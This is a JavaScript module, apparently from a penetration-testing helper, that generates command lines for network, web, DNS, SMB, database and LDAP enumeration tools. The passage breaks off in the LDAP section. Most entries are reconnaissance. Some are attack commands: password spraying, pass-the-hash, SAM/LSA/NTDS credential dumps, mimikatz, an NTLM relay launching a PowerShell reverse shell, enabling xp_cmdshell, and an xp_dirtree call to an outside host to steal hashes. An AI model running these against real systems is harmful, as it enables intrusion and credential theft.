// Comprehensive tool definitions with extensive command generation logic
// Based on deep research of all enumeration tools and their complete syntax options

export const toolCategories = [
    {
        id: 'network',
        name: 'Network Scanning',
        icon: '🌐',
        tools: [
            {
                id: 'nmap',
                name: 'Nmap',
                description: 'Network Mapper - Port scanning and service detection',
                generateCommand: (ip) => `nmap -sV -sC -p- -oA nmap_full ${ip}`,
                variants: [
                    { name: 'Quick Scan', cmd: (ip) => `nmap -T4 -F ${ip}` },
                    { name: 'Full TCP', cmd: (ip) => `nmap -sV -sC -p- -T4 -oA full_tcp ${ip}` },
                    { name: 'Full UDP', cmd: (ip) => `sudo nmap -sU -sV --top-ports 1000 -T4 -oA full_udp ${ip}` },
                    { name: 'Stealth SYN', cmd: (ip) => `sudo nmap -sS -sV -sC -T4 -p- ${ip}` },
                    { name: 'OS Detection', cmd: (ip) => `sudo nmap -O -sV --osscan-guess ${ip}` },
                    { name: 'Aggressive', cmd: (ip) => `sudo nmap -A -T4 -v ${ip}` },
                    { name: 'Vuln Scripts', cmd: (ip) => `nmap --script vuln -sV -p- ${ip}` },
                    { name: 'All Safe Scripts', cmd: (ip) => `nmap --script=default,discovery,safe -sV ${ip}` },
                    { name: 'Top 1000 Ports', cmd: (ip) => `nmap --top-ports 1000 -sV -sC ${ip}` },
                    { name: 'With Timing', cmd: (ip) => `nmap -p- -T4 --min-rate 1000 --max-retries 3 ${ip}` },
                    { name: 'Firewall Evasion', cmd: (ip) => `nmap -f -D RND:10 --data-length 24 ${ip}` },
                ]
            },
            {
                id: 'masscan',
                name: 'Masscan',
                description: 'Ultra-fast TCP port scanner (millions of packets per second)',
                generateCommand: (ip) => `sudo masscan -p1-65535 ${ip} --rate=10000 -oJ masscan.json`,
                variants: [
                    { name: 'Fast All Ports', cmd: (ip) => `sudo masscan -p1-65535 ${ip} --rate=10000` },
                    { name: 'Top Ports', cmd: (ip) => `sudo masscan -p20,21,22,23,25,53,80,110,143,443,445,3306,3389,8080,8443 ${ip} --rate=10000` },
                    { name: 'Banner Grab', cmd: (ip) => `sudo masscan -p1-65535 ${ip} --rate=10000 --banners` },
                    { name: 'Multi-Output', cmd: (ip) => `sudo masscan -p1-65535 ${ip} --rate=10000 -oX masscan.xml -oG masscan.grep -oJ masscan.json` },
                    { name: 'Top 1000', cmd: (ip) => `sudo masscan ${ip} --top-ports 1000 --rate=10000` },
                ]
            },
            {
                id: 'rustscan',
                name: 'RustScan',
                description: 'Ultra-fast port scanner with automatic Nmap integration',
                generateCommand: (ip) => `rustscan -a ${ip} --ulimit 5000 -- -sV -sC -oA rustscan`,
                variants: [
                    { name: 'Quick', cmd: (ip) => `rustscan -a ${ip}` },
                    { name: 'With Scripts', cmd: (ip) => `rustscan -a ${ip} --ulimit 5000 -- -sV -sC` },
                    { name: 'All Ports+Scripts', cmd: (ip) => `rustscan -a ${ip} --ulimit 5000 -- -p- -sV -sC` },
                    { name: 'Aggressive', cmd: (ip) => `rustscan -a ${ip} --ulimit 5000 -- -A` },
                    { name: 'Top 1000', cmd: (ip) => `rustscan -a ${ip} --top -- -sV` },
                    { name: 'Vuln Scan', cmd: (ip) => `rustscan -a ${ip} --ulimit 5000 -- -sV --script vuln` },
                ]
            },
        ]
    },
    {
        id: 'web-enum',
        name: 'Web Enumeration & Fuzzing',
        icon: '🔍',
        tools: [
            {
                id: 'gobuster',
                name: 'Gobuster',
                description: 'Directory/file/DNS/VHost brute-forcer written in Go',
                generateCommand: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,html,txt -o gobuster.txt`,
                variants: [
                    { name: 'Common Dirs', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt` },
                    { name: 'Large List', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt` },
                    { name: 'With Extensions', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -x php,html,txt,js,asp,aspx,jsp` },
                    { name: 'Recursive', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt -r` },
                    { name: 'DNS Subdomain', cmd: (ip) => `gobuster dns -d ${ip} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` },
                    { name: 'VHost Enum', cmd: (ip) => `gobuster vhost -u http://${ip} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` },
                    { name: 'Status Codes', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt -s "200,204,301,302,307,401,403"` },
                    { name: 'Large Files', cmd: (ip) => `gobuster dir -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -e` },
                ]
            },
            {
                id: 'ffuf',
                name: 'Ffuf',
                description: 'Fast web fuzzer with advanced filtering and matching',
                generateCommand: (ip) => `ffuf -u http://${ip}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -mc 200,301,302,403 -o ffuf.json`,
                variants: [
                    { name: 'Dir Fuzz', cmd: (ip) => `ffuf -u http://${ip}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403` },
                    { name: 'Extensions', cmd: (ip) => `ffuf -u http://${ip}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.html,.txt,.js,.asp,.aspx,.jsp` },
                    { name: 'Subdomain', cmd: (ip) => `ffuf -u http://FUZZ.${ip} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200` },
                    { name: 'Parameter Fuzz', cmd: (ip) => `ffuf -u http://${ip}/?FUZZ=test -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt` },
                    { name: 'POST Fuzz', cmd: (ip) => `ffuf -u http://${ip}/login -w /usr/share/wordlists/rockyou.txt -X POST -d "username=admin&password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -fc 401` },
                    { name: 'VHost Fuzz', cmd: (ip) => `ffuf -u http://${ip} -H "Host: FUZZ.${ip}" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200 -fs 1234` },
                    { name: 'Recursive', cmd: (ip) => `ffuf -u http://${ip}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -recursion -recursion-depth 2` },
                    { name: 'Auto-Calibrate', cmd: (ip) => `ffuf -u http://${ip}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -ac` },
                    { name: 'API Endpoints', cmd: (ip) => `ffuf -u http://${ip}/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt` },
                ]
            },
            {
                id: 'feroxbuster',
                name: 'Feroxbuster',
                description: 'Fast recursive content discovery in Rust',
                generateCommand: (ip) => `feroxbuster -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -x php,html,txt -o ferox.txt`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `feroxbuster -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt` },
                    { name: 'Recursive', cmd: (ip) => `feroxbuster -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt --depth 4` },
                    { name: 'Extensions', cmd: (ip) => `feroxbuster -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt,js,asp,aspx,jsp` },
                    { name: 'Extract Links', cmd: (ip) => `feroxbuster -u http://${ip} -w /usr/share/seclists/Discovery/Web-Content/common.txt --extract-links` },
                ]
            },
            {
                id: 'wfuzz',
                name: 'Wfuzz',
                description: 'Web application fuzzer with multiple injection points',
                generateCommand: (ip) => `wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 http://${ip}/FUZZ`,
                variants: [
                    { name: 'Dir Fuzz', cmd: (ip) => `wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 http://${ip}/FUZZ` },
                    { name: 'Subdomain', cmd: (ip) => `wfuzz -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host: FUZZ.${ip}" --hc 404 http://${ip}` },
                    { name: 'Parameter', cmd: (ip) => `wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt --hc 404 http://${ip}?FUZZ=test` },
                    { name: 'POST Fuzz', cmd: (ip) => `wfuzz -c -z file,/usr/share/wordlists/rockyou.txt -d "username=admin&password=FUZZ" --hc 404 http://${ip}/login` },
                ]
            },
        ]
    },
    {
        id: 'web-scan',
        name: 'Web Scanning & Analysis',
        icon: '🕸️',
        tools: [
            {
                id: 'nikto',
                name: 'Nikto',
                description: 'Web server scanner with 6,700+ vulnerability checks',
                generateCommand: (ip) => `nikto -h http://${ip} -o nikto_scan.html -Format htm`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `nikto -h http://${ip}` },
                    { name: 'SSL/TLS', cmd: (ip) => `nikto -h https://${ip} -ssl` },
                    { name: 'All Plugins', cmd: (ip) => `nikto -h http://${ip} -Plugins '@@ALL'` },
                    { name: 'Tuning 123bde', cmd: (ip) => `nikto -h http://${ip} -Tuning 123bde` },
                    { name: 'Injection Tests', cmd: (ip) => `nikto -h http://${ip} -Tuning 4` },
                    { name: 'SQL Injection', cmd: (ip) => `nikto -h http://${ip} -Tuning 9` },
                    { name: 'Command Exec', cmd: (ip) => `nikto -h http://${ip} -Tuning 8` },
                    { name: 'Auth Bypass', cmd: (ip) => `nikto -h http://${ip} -Tuning a` },
                    { name: 'DoS Tests', cmd: (ip) => `nikto -h http://${ip} -Tuning 6` },
                    { name: 'IDS Evasion', cmd: (ip) => `nikto -h http://${ip} -evasion 1234567` },
                ]
            },
            {
                id: 'whatweb',
                name: 'WhatWeb',
                description: 'Web technology fingerprinting (1800+ plugins)',
                generateCommand: (ip) => `whatweb -v -a 3 http://${ip}`,
                variants: [
                    { name: 'Quick', cmd: (ip) => `whatweb http://${ip}` },
                    { name: 'Aggressive', cmd: (ip) => `whatweb -v -a 3 http://${ip}` },
                    { name: 'JSON Output', cmd: (ip) => `whatweb --log-json=whatweb.json http://${ip}` },
                    { name: 'URL File', cmd: (ip) => `whatweb -i urls.txt -a 3` },
                ]
            },
            {
                id: 'nuclei',
                name: 'Nuclei',
                description: 'Template-based vulnerability scanner (5000+ templates)',
                generateCommand: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/ -severity critical,high,medium -o nuclei.txt`,
                variants: [
                    { name: 'All Templates', cmd: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/` },
                    { name: 'Critical/High', cmd: (ip) => `nuclei -u http://${ip} -severity critical,high` },
                    { name: 'CVEs Only', cmd: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/cves/` },
                    { name: 'Tech Detect', cmd: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/technologies/` },
                    { name: 'Exposed Panels', cmd: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/exposed-panels/` },
                    { name: 'Misconfigs', cmd: (ip) => `nuclei -u http://${ip} -t ~/nuclei-templates/misconfiguration/` },
                    { name: 'Auto Scan', cmd: (ip) => `nuclei -u http://${ip} -as` },
                    { name: 'With Tags', cmd: (ip) => `nuclei -u http://${ip} -tags cve,oast,rce` },
                ]
            },
            {
                id: 'wpscan',
                name: 'WPScan',
                description: 'WordPress security scanner',
                generateCommand: (ip) => `wpscan --url http://${ip} --enumerate ap,at,cb,dbe,u --api-token YOUR_API_TOKEN`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `wpscan --url http://${ip}` },
                    { name: 'Full Enum', cmd: (ip) => `wpscan --url http://${ip} --enumerate ap,at,tt,cb,dbe,u,m` },
                    { name: 'Aggressive', cmd: (ip) => `wpscan --url http://${ip} --enumerate ap,at,u --plugins-detection aggressive` },
                    { name: 'Password Attack', cmd: (ip) => `wpscan --url http://${ip} --enumerate u --passwords /usr/share/wordlists/rockyou.txt` },
                ]
            },
        ]
    },
    {
        id: 'crawling',
        name: 'Crawling & URL Harvesting',
        icon: '🕷️',
        tools: [
            {
                id: 'httpx',
                name: 'Httpx',
                description: 'Fast HTTP toolkit - probe and validate live hosts',
                generateCommand: (ip) => `echo ${ip} | httpx -sc -title -tech-detect -o httpx.txt`,
                variants: [
                    { name: 'Basic Probe', cmd: (ip) => `echo ${ip} | httpx` },
                    { name: 'Full Info', cmd: (ip) => `echo ${ip} | httpx -sc -title -tech-detect -web-server -cl -ip` },
                    { name: 'Status Code', cmd: (ip) => `echo ${ip} | httpx -sc -mc 200,301,302,403` },
                    { name: 'Screenshot', cmd: (ip) => `echo ${ip} | httpx -screenshot -system-chrome` },
                    { name: 'Tech Detect', cmd: (ip) => `echo ${ip} | httpx -td -json -o httpx.json` },
                    { name: 'From File', cmd: (ip) => `httpx -l targets.txt -sc -title` },
                    { name: 'Match String', cmd: (ip) => `echo ${ip} | httpx -ms "Admin Panel"` },
                    { name: 'Filter Length', cmd: (ip) => `echo ${ip} | httpx -fl 1234` },
                ]
            },
            {
                id: 'hakrawler',
                name: 'Hakrawler',
                description: 'Fast web crawler for discovering endpoints and assets',
                generateCommand: (ip) => `echo http://${ip} | hakrawler -d 3 -subs`,
                variants: [
                    { name: 'Basic Crawl', cmd: (ip) => `echo http://${ip} | hakrawler` },
                    { name: 'Deep Crawl', cmd: (ip) => `echo http://${ip} | hakrawler -d 5` },
                    { name: 'With Subs', cmd: (ip) => `echo http://${ip} | hakrawler -subs` },
                    { name: 'JSON Output', cmd: (ip) => `echo http://${ip} | hakrawler -json` },
                    { name: 'With Headers', cmd: (ip) => `echo http://${ip} | hakrawler -h "Cookie: session=abc"` },
                    { name: 'Insecure', cmd: (ip) => `echo http://${ip} | hakrawler -insecure -d 3` },
                    { name: 'In Scope', cmd: (ip) => `echo http://${ip}/admin | hakrawler -i -d 2` },
                ]
            },
            {
                id: 'katana',
                name: 'Katana',
                description: 'Next-gen crawling framework with headless mode',
                generateCommand: (ip) => `katana -u http://${ip} -d 5 -jc -kf all -o katana.txt`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `katana -u http://${ip}` },
                    { name: 'Deep+JS', cmd: (ip) => `katana -u http://${ip} -d 5 -jc -kf all` },
                    { name: 'Headless', cmd: (ip) => `katana -u http://${ip} -headless -jc` },
                    { name: 'Form Extract', cmd: (ip) => `katana -u http://${ip} -fx -aff` },
                    { name: 'JSON Output', cmd: (ip) => `katana -u http://${ip} -j -o katana.json` },
                    { name: 'No Scope', cmd: (ip) => `katana -u http://${ip} -ns -d 3` },
                    { name: 'Passive Mode', cmd: (ip) => `katana -u http://${ip} -ps -pss waybackarchive,commoncrawl` },
                    { name: 'With Scope', cmd: (ip) => `katana -u http://${ip} -cs "http://${ip}/*"` },
                ]
            },
            {
                id: 'gau',
                name: 'Gau (GetAllUrls)',
                description: 'Fetch URLs from AlienVault, Wayback, CommonCrawl',
                generateCommand: (ip) => `echo ${ip} | gau --subs --o gau.txt`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `echo ${ip} | gau` },
                    { name: 'With Subs', cmd: (ip) => `echo ${ip} | gau --subs` },
                    { name: 'Filter Status', cmd: (ip) => `echo ${ip} | gau --filter-status 200,301,302` },
                    { name: 'Blacklist Ext', cmd: (ip) => `echo ${ip} | gau -b jpg,jpeg,png,gif,css` },
                    { name: 'JSON Output', cmd: (ip) => `echo ${ip} | gau --json` },
                    { name: 'From File', cmd: (ip) => `cat domains.txt | gau --subs -o all_urls.txt` },
                ]
            },
            {
                id: 'waybackurls',
                name: 'Waybackurls',
                description: 'Fetch URLs from the Wayback Machine',
                generateCommand: (ip) => `echo ${ip} | waybackurls`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `echo ${ip} | waybackurls` },
                    { name: 'No Subs', cmd: (ip) => `echo ${ip} | waybackurls -no-subs` },
                    { name: 'JSON', cmd: (ip) => `echo ${ip} | waybackurls -json` },
                    { name: 'From File', cmd: (ip) => `cat domains.txt | waybackurls > urls.txt` },
                ]
            },
        ]
    },
    {
        id: 'dns',
        name: 'DNS Enumeration',
        icon: '🌍',
        tools: [
            {
                id: 'dnsrecon',
                name: 'DNSRecon',
                description: 'Advanced DNS enumeration and zone transfer testing',
                generateCommand: (ip) => `dnsrecon -d ${ip} -t std,brt,srv,axfr -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -o dnsrecon.json`,
                variants: [
                    { name: 'Standard', cmd: (ip) => `dnsrecon -d ${ip}` },
                    { name: 'Zone Transfer', cmd: (ip) => `dnsrecon -d ${ip} -t axfr` },
                    { name: 'Brute Force', cmd: (ip) => `dnsrecon -d ${ip} -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` },
                    { name: 'Reverse Lookup', cmd: (ip) => `dnsrecon -r ${ip}/24` },
                    { name: 'SRV Records', cmd: (ip) => `dnsrecon -d ${ip} -t srv` },
                    { name: 'All Types', cmd: (ip) => `dnsrecon -d ${ip} -t std,brt,srv,axfr` },
                    { name: 'Cache Snooping', cmd: (ip) => `dnsrecon -d ${ip} -t snoop -D /usr/share/seclists/Discovery/DNS/dns-snooping.txt` },
                ]
            },
            {
                id: 'dnsenum',
                name: 'DNSenum',
                description: 'Perl script for DNS enumeration',
                generateCommand: (ip) => `dnsenum --enum ${ip} -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -o dnsenum.txt`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `dnsenum ${ip}` },
                    { name: 'With Brute', cmd: (ip) => `dnsenum --enum ${ip} -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` },
                    { name: 'No Reverse', cmd: (ip) => `dnsenum --noreverse ${ip}` },
                    { name: 'Threads', cmd: (ip) => `dnsenum ${ip} --threads 10` },
                ]
            },
            {
                id: 'subfinder',
                name: 'Subfinder',
                description: 'Passive subdomain discovery tool',
                generateCommand: (ip) => `subfinder -d ${ip} -all -o subdomains.txt`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `subfinder -d ${ip}` },
                    { name: 'All Sources', cmd: (ip) => `subfinder -d ${ip} -all` },
                    { name: 'Recursive', cmd: (ip) => `subfinder -d ${ip} -recursive` },
                    { name: 'With IPs', cmd: (ip) => `subfinder -d ${ip} -nW -o subdomains.txt` },
                    { name: 'Silent', cmd: (ip) => `subfinder -d ${ip} -silent` },
                ]
            },
            {
                id: 'amass',
                name: 'Amass',
                description: 'In-depth DNS enumeration and network mapping',
                generateCommand: (ip) => `amass enum -d ${ip} -o amass.txt`,
                variants: [
                    { name: 'Passive', cmd: (ip) => `amass enum -passive -d ${ip}` },
                    { name: 'Active', cmd: (ip) => `amass enum -active -d ${ip} -brute -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` },
                    { name: 'Brute Force', cmd: (ip) => `amass enum -d ${ip} -brute -min-for-recursive 2` },
                    { name: 'Show Sources', cmd: (ip) => `amass enum -d ${ip} -src` },
                    { name: 'Database', cmd: (ip) => `amass db -d ${ip} -list` },
                ]
            },
            {
                id: 'dig',
                name: 'Dig',
                description: 'DNS lookup utility',
                generateCommand: (ip) => `dig AXFR @${ip} example.com`,
                variants: [
                    { name: 'Zone Transfer', cmd: (ip) => `dig AXFR @${ip} example.com` },
                    { name: 'MX Record', cmd: (ip) => `dig mx ${ip} | grep "MX" | grep -v ";"` },
                ]
            },
            {
                id: 'host',
                name: 'Host',
                description: 'DNS lookup utility',
                generateCommand: (ip) => `host ${ip}`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `host ${ip}` },
                    { name: 'MX Records', cmd: (ip) => `host -t MX ${ip}` },
                    { name: 'A Records', cmd: (ip) => `host -t A ${ip}` },
                ]
            },
        ]
    },
    {
        id: 'smb',
        name: 'SMB/Windows Enumeration',
        icon: '💻',
        tools: [
            {
                id: 'enum4linux',
                name: 'Enum4linux',
                description: 'SMB/Windows enumeration wrapper for Samba tools',
                generateCommand: (ip) => `enum4linux -a ${ip} | tee enum4linux.txt`,
                variants: [
                    { name: 'All', cmd: (ip) => `enum4linux -a ${ip}` },
                    { name: 'Users', cmd: (ip) => `enum4linux -U ${ip}` },
                    { name: 'Shares', cmd: (ip) => `enum4linux -S ${ip}` },
                    { name: 'Groups', cmd: (ip) => `enum4linux -G ${ip}` },
                    { name: 'Detailed Users', cmd: (ip) => `enum4linux -U -d ${ip}` },
                    { name: 'Password Policy', cmd: (ip) => `enum4linux -P ${ip}` },
                    { name: 'RID Cycling', cmd: (ip) => `enum4linux -r ${ip}` },
                    { name: 'RID Range', cmd: (ip) => `enum4linux -R 500-550,1000-1050 ${ip}` },
                    { name: 'With Creds', cmd: (ip) => `enum4linux -u username -p password -a ${ip}` },
                ]
            },
            {
                id: 'enum4linux-ng',
                name: 'Enum4linux-ng',
                description: 'Modern Python rewrite of enum4linux',
                generateCommand: (ip) => `enum4linux-ng ${ip} -A -oJ enum4linux-ng.json`,
                variants: [
                    { name: 'All', cmd: (ip) => `enum4linux-ng ${ip} -A` },
                    { name: 'Users', cmd: (ip) => `enum4linux-ng ${ip} -U` },
                    { name: 'Groups', cmd: (ip) => `enum4linux-ng ${ip} -G` },
                    { name: 'Shares', cmd: (ip) => `enum4linux-ng ${ip} -S` },
                    { name: 'RID Cycling', cmd: (ip) => `enum4linux-ng ${ip} -R` },
                    { name: 'JSON Output', cmd: (ip) => `enum4linux-ng ${ip} -A -oJ output.json` },
                ]
            },
            {
                id: 'smbclient',
                name: 'SMBClient',
                description: 'FTP-like client to access SMB/CIFS resources',
                generateCommand: (ip) => `smbclient -L //${ip} -N`,
                variants: [
                    { name: 'List Shares', cmd: (ip) => `smbclient -L //${ip} -N` },
                    { name: 'Connect Share', cmd: (ip) => `smbclient //${ip}/SHARENAME -U username` },
                    { name: 'With Creds', cmd: (ip) => `smbclient -L //${ip} -U username%password` },
                    { name: 'Kerberos', cmd: (ip) => `smbclient -L //${ip} -k` },
                ]
            },
            {
                id: 'smbmap',
                name: 'SMBMap',
                description: 'SMB enumeration tool',
                generateCommand: (ip) => `smbmap -H ${ip}`,
                variants: [
                    { name: 'Anonymous', cmd: (ip) => `smbmap -H ${ip}` },
                    { name: 'Recursive', cmd: (ip) => `smbmap -H ${ip} -R` },
                    { name: 'With Creds', cmd: (ip) => `smbmap -H ${ip} -u username -p password` },
                    { name: 'Download File', cmd: (ip) => `smbmap -H ${ip} -u username -p password --download 'SHARE\\path\\file'` },
                    { name: 'Upload File', cmd: (ip) => `smbmap -H ${ip} -u username -p password --upload './file' 'SHARE\\path\\file'` },
                    { name: 'Execute Cmd', cmd: (ip) => `smbmap -H ${ip} -u username -p password -x 'whoami'` },
                ]
            },
            {
                id: 'crackmapexec',
                name: 'CrackMapExec',
                description: 'Post-exploitation tool for large Active Directory networks',
                generateCommand: (ip) => `crackmapexec smb ${ip} -u '' -p '' --shares`,
                variants: [
                    { name: 'Anonymous', cmd: (ip) => `crackmapexec smb ${ip} -u '' -p ''` },
                    { name: 'Shares', cmd: (ip) => `crackmapexec smb ${ip} -u '' -p '' --shares` },
                    { name: 'Users', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password --users` },
                    { name: 'Groups', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password --groups` },
                    { name: 'Password Spray', cmd: (ip) => `crackmapexec smb ${ip} -u users.txt -p password` },
                    { name: 'Pass-the-Hash', cmd: (ip) => `crackmapexec smb ${ip} -u username -H NTHASH` },
                    { name: 'SAM Dump', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password --sam` },
                    { name: 'LSA Dump', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password --lsa` },
                    { name: 'NTDS Dump', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password --ntds` },
                    { name: 'Mimikatz', cmd: (ip) => `crackmapexec smb ${ip} -u username -p password -M mimikatz` },
                    { name: 'BloodHound', cmd: (ip) => `crackmapexec ldap ${ip} -u username -p password -M bloodhound` },
                    { name: 'Logged-on Users', cmd: (ip) => `crackmapexec smb ${ip} -u administrator -p 'Password123!' --loggedon-users` },
                    { name: 'SAM Database', cmd: (ip) => `crackmapexec smb ${ip} -u administrator -p 'Password123!' --sam` },
                    { name: 'Pass-The-Hash', cmd: (ip) => `crackmapexec smb ${ip} -u Administrator -H 2B576ACBE6BCFDA7294D6BD18041B8FE` },
                ]
            },
            {
                id: 'impacket-smb',
                name: 'Impacket SMB',
                description: 'Impacket tools for SMB exploitation',
                generateCommand: (ip) => `impacket-psexec administrator:'Password123!'@${ip}`,
                variants: [
                    { name: 'PsExec', cmd: (ip) => `impacket-psexec administrator:'Password123!'@${ip}` },
                    { name: 'NTLM Relay (SAM)', cmd: (ip) => `impacket-ntlmrelayx --no-http-server -smb2support -t ${ip}` },
                    { name: 'NTLM Relay (Shell)', cmd: (ip) => `impacket-ntlmrelayx --no-http-server -smb2support -t ${ip} -c 'powershell -e <base64_rev_shell>'` },
                ]
            },
        ]
    },
    {
        id: 'database',
        name: 'Database Enumeration',
        icon: '🗄️',
        tools: [
            {
                id: 'sqlmap',
                name: 'SQLMap',
                description: 'Automatic SQL injection and database takeover tool',
                generateCommand: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --dbs`,
                variants: [
                    { name: 'Find DBs', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --dbs` },
                    { name: 'Dump All', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --dump-all --exclude-sysdbs` },
                    { name: 'OS Shell', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --os-shell` },
                    { name: 'From Request', cmd: (ip) => `sqlmap -r request.txt --batch --dbs` },
                    { name: 'POST Data', cmd: (ip) => `sqlmap -u "http://${ip}/login" --data="username=admin&password=test" --batch --dbs` },
                    { name: 'Level 5 Risk 3', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --level=5 --risk=3 --dbs` },
                    { name: 'Tamper Space2Comment', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --tamper=space2comment --dbs` },
                    { name: 'Tamper Charencode', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --tamper=charencode --dbs` },
                    { name: 'Boolean Blind', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --technique=B --dbs` },
                    { name: 'Time Blind', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --technique=T --time-sec=10 --dbs` },
                    { name: 'UNION Query', cmd: (ip) => `sqlmap -u "http://${ip}/?id=1" --batch --technique=U --dbs` },
                    { name: 'List Tampers', cmd: (ip) => `sqlmap --list-tampers` },
                ]
            },
            {
                id: 'mysql',
                name: 'MySQL Client',
                description: 'MySQL command-line client',
                generateCommand: (ip) => `mysql -h ${ip} -u root -p`,
                variants: [
                    { name: 'Connect', cmd: (ip) => `mysql -h ${ip} -u root -p` },
                    { name: 'No Password', cmd: (ip) => `mysql -h ${ip} -u root` },
                    { name: 'Show Databases', cmd: (ip) => `mysql -h ${ip} -u root -p -e "SHOW DATABASES;"` },
                    { name: 'Version', cmd: (ip) => `mysql -h ${ip} -u root -p -e "SELECT @@version;"` },
                ]
            },
            {
                id: 'mssql',
                name: 'MSSQL',
                description: 'Microsoft SQL Server enumeration',
                generateCommand: (ip) => `crackmapexec mssql ${ip} -u username -p password -q "SELECT @@version"`,
                variants: [
                    { name: 'Version', cmd: (ip) => `crackmapexec mssql ${ip} -u username -p password -q "SELECT @@version"` },
                    { name: 'List Databases', cmd: (ip) => `crackmapexec mssql ${ip} -u username -p password -q "SELECT name FROM master.dbo.sysdatabases"` },
                    { name: 'Enable xp_cmdshell', cmd: (ip) => `crackmapexec mssql ${ip} -u username -p password -M mssql_priv` },
                ]
            },
            {
                id: 'sqlcmd',
                name: 'Sqlcmd (MSSQL)',
                description: 'Command-line tool for Microsoft SQL Server',
                generateCommand: (ip) => `sqlcmd -S ${ip} -U julio -P 'MyPassword!' -y 30 -Y 30`,
                variants: [
                    { name: 'Connect', cmd: (ip) => `sqlcmd -S ${ip} -U julio -P 'MyPassword!' -y 30 -Y 30` },
                    { name: 'List DBs', cmd: (ip) => `sqlcmd -S ${ip} -U julio -P 'MyPassword!' -Q "SELECT name FROM master.dbo.sysdatabases"` },
                    { name: 'Enable Cmdshell', cmd: (ip) => `sqlcmd -S ${ip} -U sa -P 'Password' -Q "EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE; EXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE;"` },
                    { name: 'Read file', cmd: (ip) => `sqlcmd -S ${ip} -U sa -P 'Password' -Q "SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents"` },
                    { name: 'Steal Hash', cmd: (ip) => `sqlcmd -S ${ip} -U sa -P 'Password' -Q "EXEC master..xp_dirtree '\\\\10.10.110.17\\share\\', 1, 1"` },
                ]
            },
            {
                id: 'sqsh',
                name: 'Sqsh (MSSQL Linux)',
                description: 'SQL Shell for connecting to MSSQL from Linux',
                generateCommand: (ip) => `sqsh -S ${ip} -U julio -P 'MyPassword!'`,
                variants: [
                    { name: 'Standard', cmd: (ip) => `sqsh -S ${ip} -U julio -P 'MyPassword!'` },
                    { name: 'Windows Auth', cmd: (ip) => `sqsh -S ${ip} -U ".\\\\julio" -P 'MyPassword!'` },
                ]
            },
        ]
    },
    {
        id: 'ldap',
        name: 'LDAP/Active Directory',
        icon: '🔐',
        tools: [
            {
                id: 'ldapsearch',
                name: 'LDAPSearch',
                description: 'LDAP query tool for Active Directory enumeration',
                generateCommand: (ip) => `ldapsearch -x -h ${ip} -s base namingcontexts`,
